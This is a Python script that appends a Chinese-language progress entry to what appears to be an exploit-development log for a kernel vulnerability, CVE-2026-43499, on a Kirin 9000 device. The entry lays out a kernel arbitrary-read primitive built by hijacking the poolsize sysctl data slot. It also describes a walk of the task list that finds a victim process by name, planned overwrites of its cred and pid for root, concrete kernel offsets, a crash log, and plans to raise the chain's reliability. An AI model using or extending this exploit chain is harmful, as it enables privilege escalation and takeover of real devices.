#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Append §77: the kread + task-walk implementation, its first run, and the
reliability ceiling that now dominates."""
import io
import os

LOG = r'E:\Kirin9000-43499\work\cve-2026-43499-revisit.md'

TEXT = r"""
---

## §77 第 77 轮：kread + task 链表走查已进 exploit，可靠性成了新瓶颈

### 77.1 实现（`GLK_TASK_WALK`）

在 `w2()` 的 L5 段里加了三个东西（都已编译通过）：

```cpp
const uintptr_t pool_data_slot =
    data_alias(KIMAGE_TEXT_BASE + 0x03b5e5f0);      // poolsize 条目的 data 槽

kread32(A):  l5_write(pool_data_slot, A);            // 让 data = A
             open/read("/proc/sys/kernel/random/poolsize") → *(int*)A

kread64(A) = kread32(A) | (kread32(A+4) << 32)

victim_task = child_task;                            // 默认还是 perf 泄漏
if (GLK_TASK_WALK) {
    cur = kread64(init_task_alias + 0x540) - 0x538;  // tasks.prev，一跳到尾
    for (hop < 6) {
        w0 = kread32(cur + 0x830);                   // "ghos"
        w1 = kread32(cur + 0x834);                   // "leaf"
        if (w0 == 0x736f6867 && w1 == 0x6661656c) { victim_task = cur; break; }
        cur = kread64(cur + 0x540) - 0x538;
    }
}
// 之后的 cred / pid0 两笔都改用 victim_task
```

`comm` 只读 4 字节 ×2，且副作用（`A+8`）落在 `comm[8..12]` 里 —— 安全（§76.5）。

### 77.2 第一次实跑：第一笔 kread 就 panic

```
child_pid=482 child_task=0xffffff80cb1cbd00
L5 kread: data slot attempt 1/2 target=0xffffff8003bde5f0 value=0xffffff8003774ec0
=== kread: data slot === target=0xffffff8003bde5f0 mode=2 leaf=0
（设备重启）
```

写本身没问题（这个目标在 shell 侧 `success=1` 过好几次），是 §61 那条老问题：
**链有概率在 `+0x1f8`（`waiter->lock`）上断，断了就 panic**。

### 77.3 可靠性算术（现在这是主要矛盾）

* shell 侧的 `pool_scan.sh` 运行里 `success=1` 大约占 2/3；
* 一次 kread = 1 次 attack_write ⇒ 每次约 1/3 概率直接重启；
* 走查设计需要 4–6 次 kread ⇒ **整条链成功率 ≈ 0.7^5 ≈ 17%**，而且失败是
  "重启 + 丢日志"。

所以在跑 L5 之前，必须先把"单次写的成功率"提上去，或者把 kread 次数压下来：

1. **压 kread 次数**：`init_task.tasks.prev` 一跳就是最近的 fork，而 victim 就是我们
   刚 fork 的 ⇒ **0 次验证**也能赌（1 次 kread64 = 2 次 4 字节读）；验证改用
   **写**（把 `comm` 写成已知指针，再用 `M` 读长度）—— 写和读同样要过链，但少一半次数。
   最省：`prev` 的低/高两半（2 次写）+ cred 写（1 次）+ pid0 写（1 次）= **4 次**。
2. **提成功率**：`GLK_SHIFT` 之间明显不同（`-2` 老配方 30+ 次全灭；`4` 有 2/3 成功）；
   值得系统扫 `SHIFT = 0..8` 各 8 次，统计 `success=1` 的占比，挑最高的那个。
3. **让失败不致命**：仍然没有 `panic_on_oops` 的写法（HKIP/权限都不给），
   所以只能靠成功率。

### 77.4 下一轮

1. **扫 SHIFT 求成功率**（机械、便宜：每格 8 次，只看日志里 `success=1` 的占比）。
2. 用最高成功率的 SHIFT 跑 §77.3 的"4 次写"版 L5。

### 77.5 本轮产物

| 文件 | 内容 |
|---|---|
| `ghostlock-app/.../cve_2026_43499_backend.cpp` | `kread32/kread64` + `GLK_TASK_WALK` 走查（`patch_task_walk.py`） |
| `_work/dev/l5_walk.sh` | 带 walk 的 L5 跑法 |
"""

with io.open(LOG, 'a', encoding='utf-8', newline='\n') as fh:
    fh.write(TEXT)

print('appended', len(TEXT), 'chars ->', os.path.getsize(LOG), 'bytes')
